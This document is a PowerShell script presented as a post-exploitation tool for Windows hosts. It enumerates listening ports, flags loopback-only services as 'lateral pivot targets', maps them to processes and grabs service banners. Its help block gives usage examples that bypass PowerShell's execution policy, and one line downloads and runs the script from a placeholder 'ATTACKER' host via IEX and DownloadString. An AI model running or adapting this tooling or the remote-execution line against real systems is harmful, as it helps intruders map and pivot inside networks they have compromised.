<#
.SYNOPSIS
    Post-exploitation internal port/service enumeration for Windows hosts.

.DESCRIPTION
    Enumerates TCP/UDP listeners on the local host, flags services bound only to
    loopback / internal interfaces (i.e. not reachable from outside the box —
    a common way to find "hidden" local DBs, management ports, agents, etc.),
    resolves the owning process, and attempts lightweight banner grabs against
    common service ports (MSSQL, MySQL, PostgreSQL, Oracle, Mongo, Redis,
    RDP/WinRM/SMB, etc.). No third-party modules required — works with
    Get-NetTCPConnection when available and falls back to netstat parsing on
    older boxes (e.g. Server 2008 R2 / PS 2.0).

.PARAMETER OutFile
    Optional path to also write a CSV of results.

.PARAMETER SkipBanners
    Skip active banner-grab connections (listing only).

.EXAMPLE
    powershell -ep bypass -f .\Invoke-InternalPortEnum.ps1
    powershell -ep bypass -f .\Invoke-InternalPortEnum.ps1 -OutFile C:\Windows\Temp\ports.csv
    IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER/Invoke-InternalPortEnum.ps1'); Invoke-InternalPortEnum
#>

function Invoke-InternalPortEnum {
    [CmdletBinding()]
    param(
        [string]$OutFile,
        [switch]$SkipBanners
    )

    $knownPorts = @{
        21    = 'FTP'
        22    = 'SSH'
        23    = 'Telnet'
        25    = 'SMTP'
        53    = 'DNS'
        80    = 'HTTP'
        88    = 'Kerberos'
        135   = 'MSRPC'
        139   = 'NetBIOS-SSN'
        389   = 'LDAP'
        443   = 'HTTPS'
        445   = 'SMB'
        464   = 'Kerberos-Change'
        465   = 'SMTPS'
        514   = 'Syslog'
        543   = 'Klogin'
        587   = 'SMTP-Submission'
        593   = 'MSRPC-HTTP'
        636  = 'LDAPS'
        873   = 'Rsync'
        1025  = 'MSRPC-Dyn'
        1433  = 'MSSQL'
        1434  = 'MSSQL-Browser'
        1521  = 'Oracle-TNS'
        2049  = 'NFS'
        2181  = 'Zookeeper'
        27017 = 'MongoDB'
        27018 = 'MongoDB'
        3000  = 'Dev-HTTP(Grafana/Node)'
        3268  = 'GC-LDAP'
        3269  = 'GC-LDAPS'
        3306  = 'MySQL'
        3389  = 'RDP'
        4506  = 'SaltStack'
        5000  = 'Dev-HTTP/Docker-Registry'
        5432  = 'PostgreSQL'
        5601  = 'Kibana'
        5672  = 'RabbitMQ'
        5900  = 'VNC'
        5985  = 'WinRM-HTTP'
        5986  = 'WinRM-HTTPS'
        6379  = 'Redis'
        7001  = 'WebLogic'
        8000  = 'Dev-HTTP'
        8080  = 'HTTP-Alt'
        8443  = 'HTTPS-Alt'
        8530  = 'WSUS'
        8531  = 'WSUS-SSL'
        9042  = 'Cassandra'
        9092  = 'Kafka'
        9200  = 'Elasticsearch'
        9300  = 'Elasticsearch-Transport'
        11211 = 'Memcached'
        15672 = 'RabbitMQ-Mgmt'
        27019 = 'MongoDB-Config'
        50000 = 'SAP'
    }

    function Get-ServiceName {
        param([int]$Port)
        if ($knownPorts.ContainsKey($Port)) { return $knownPorts[$Port] }
        return 'Unknown'
    }

    function Get-ProcNameSafe {
        param([int]$ProcId)
        if (-not $ProcId) { return 'N/A' }
        try {
            $p = Get-Process -Id $ProcId -ErrorAction Stop
            return $p.ProcessName
        } catch {
            return "PID $ProcId (unresolvable)"
        }
    }

    function Test-InternalOnly {
        param([string]$LocalAddr)
        # Loopback or link-local only == not reachable from another host at all.
        if ($LocalAddr -eq '127.0.0.1' -or $LocalAddr -eq '::1' -or $LocalAddr -like '169.254.*') {
            return $true
        }
        return $false
    }

    function Get-BannerTcp {
        param([string]$TargetHost, [int]$Port, [int]$TimeoutMs = 1500)
        $result = ''
        try {
            $client = New-Object System.Net.Sockets.TcpClient
            $iar = $client.BeginConnect($TargetHost, $Port, $null, $null)
            $ok = $iar.AsyncWaitHandle.WaitOne($TimeoutMs, $false)
            if (-not $ok) { $client.Close(); return 'no-connect' }
            $client.EndConnect($iar)
            $stream = $client.GetStream()
            $stream.ReadTimeout = $TimeoutMs

            # Send a harmless nudge for protocols that are silent until spoken to.
            switch ($Port) {
                80    { $req = "HEAD / HTTP/1.0`r`nHost: $TargetHost`r`n`r`n"; $bytes = [Text.Encoding]::ASCII.GetBytes($req); $stream.Write($bytes,0,$bytes.Length) }
                8080  { $req = "HEAD / HTTP/1.0`r`nHost: $TargetHost`r`n`r`n"; $bytes = [Text.Encoding]::ASCII.GetBytes($req); $stream.Write($bytes,0,$bytes.Length) }
                8000  { $req = "HEAD / HTTP/1.0`r`nHost: $TargetHost`r`n`r`n"; $bytes = [Text.Encoding]::ASCII.GetBytes($req); $stream.Write($bytes,0,$bytes.Length) }
                default { }
            }

            Start-Sleep -Milliseconds 200
            $buffer = New-Object byte[] 1024
            if ($stream.DataAvailable) {
                $read = $stream.Read($buffer, 0, $buffer.Length)
                if ($read -gt 0) {
                    $result = [Text.Encoding]::ASCII.GetString($buffer, 0, $read)
                    $result = ($result -replace '[\r\n]+', ' | ').Trim()
                    if ($result.Length -gt 150) { $result = $result.Substring(0,150) + '...' }
                }
            }
            $client.Close()
            if (-not $result) { $result = 'connected-no-banner' }
        } catch {
            $result = 'error'
        }
        return $result
    }

    Write-Host "[*] Enumerating listening TCP ports on $env:COMPUTERNAME ..." -ForegroundColor Cyan

    $listeners = @()

    if (Get-Command Get-NetTCPConnection -ErrorAction SilentlyContinue) {
        $conns = Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue
        foreach ($c in $conns) {
            $listeners += [pscustomobject]@{
                Proto      = 'TCP'
                LocalAddr  = $c.LocalAddress
                LocalPort  = $c.LocalPort
                PID        = $c.OwningProcess
            }
        }
        $udp = Get-NetUDPEndpoint -ErrorAction SilentlyContinue
        foreach ($u in $udp) {
            $listeners += [pscustomobject]@{
                Proto      = 'UDP'
                LocalAddr  = $u.LocalAddress
                LocalPort  = $u.LocalPort
                PID        = $u.OwningProcess
            }
        }
    } else {
        # Fallback: parse netstat -ano (works on down-level PS/Windows).
        $lines = netstat -ano | Select-Object -Skip 4
        foreach ($line in $lines) {
            $parts = ($line -replace '^\s+','') -split '\s+'
            if ($parts[0] -eq 'TCP' -and $parts[3] -eq 'LISTENING') {
                $la = $parts[1] -replace ':(\d+)$',''
                $lp = ($parts[1] -split ':')[-1]
                $listeners += [pscustomobject]@{ Proto='TCP'; LocalAddr=$la; LocalPort=[int]$lp; PID=[int]$parts[4] }
            } elseif ($parts[0] -eq 'UDP') {
                $la = $parts[1] -replace ':(\d+)$',''
                $lp = ($parts[1] -split ':')[-1]
                $listeners += [pscustomobject]@{ Proto='UDP'; LocalAddr=$la; LocalPort=[int]$lp; PID=[int]$parts[3] }
            }
        }
    }

    $listeners = $listeners | Sort-Object Proto, LocalPort -Unique

    $report = @()
    foreach ($l in $listeners) {
        $internal = Test-InternalOnly -LocalAddr $l.LocalAddr
        $svc = Get-ServiceName -Port $l.LocalPort
        $proc = Get-ProcNameSafe -ProcId $l.PID

        $banner = 'skipped'
        if (-not $SkipBanners -and $l.Proto -eq 'TCP') {
            $connectHost = if ($internal) { '127.0.0.1' } elseif ($l.LocalAddr -eq '0.0.0.0') { '127.0.0.1' } else { $l.LocalAddr }
            $banner = Get-BannerTcp -TargetHost $connectHost -Port $l.LocalPort
        }

        $report += [pscustomobject]@{
            Proto         = $l.Proto
            LocalAddr     = $l.LocalAddr
            Port          = $l.LocalPort
            InternalOnly  = $internal
            LikelyService = $svc
            Process       = $proc
            PID           = $l.PID
            Banner        = $banner
        }
    }

    $allSorted = $report | Sort-Object @{Expression='InternalOnly';Descending=$true}, Port

    Write-Host "`n[*] Internal-only / loopback-bound listeners (highest interest for lateral pivot targets):" -ForegroundColor Yellow
    $report | Where-Object { $_.InternalOnly } | Sort-Object Port | Format-Table Proto, Port, LikelyService, Process, PID, Banner -AutoSize

    Write-Host "`n[*] Full listener table:" -ForegroundColor Cyan
    $allSorted | Format-Table Proto, LocalAddr, Port, InternalOnly, LikelyService, Process, PID, Banner -AutoSize

    if ($OutFile) {
        $allSorted | Export-Csv -Path $OutFile -NoTypeInformation -Encoding ASCII
        Write-Host "[*] Results written to $OutFile" -ForegroundColor Green
    }

    return $allSorted
}

Invoke-InternalPortEnum @args
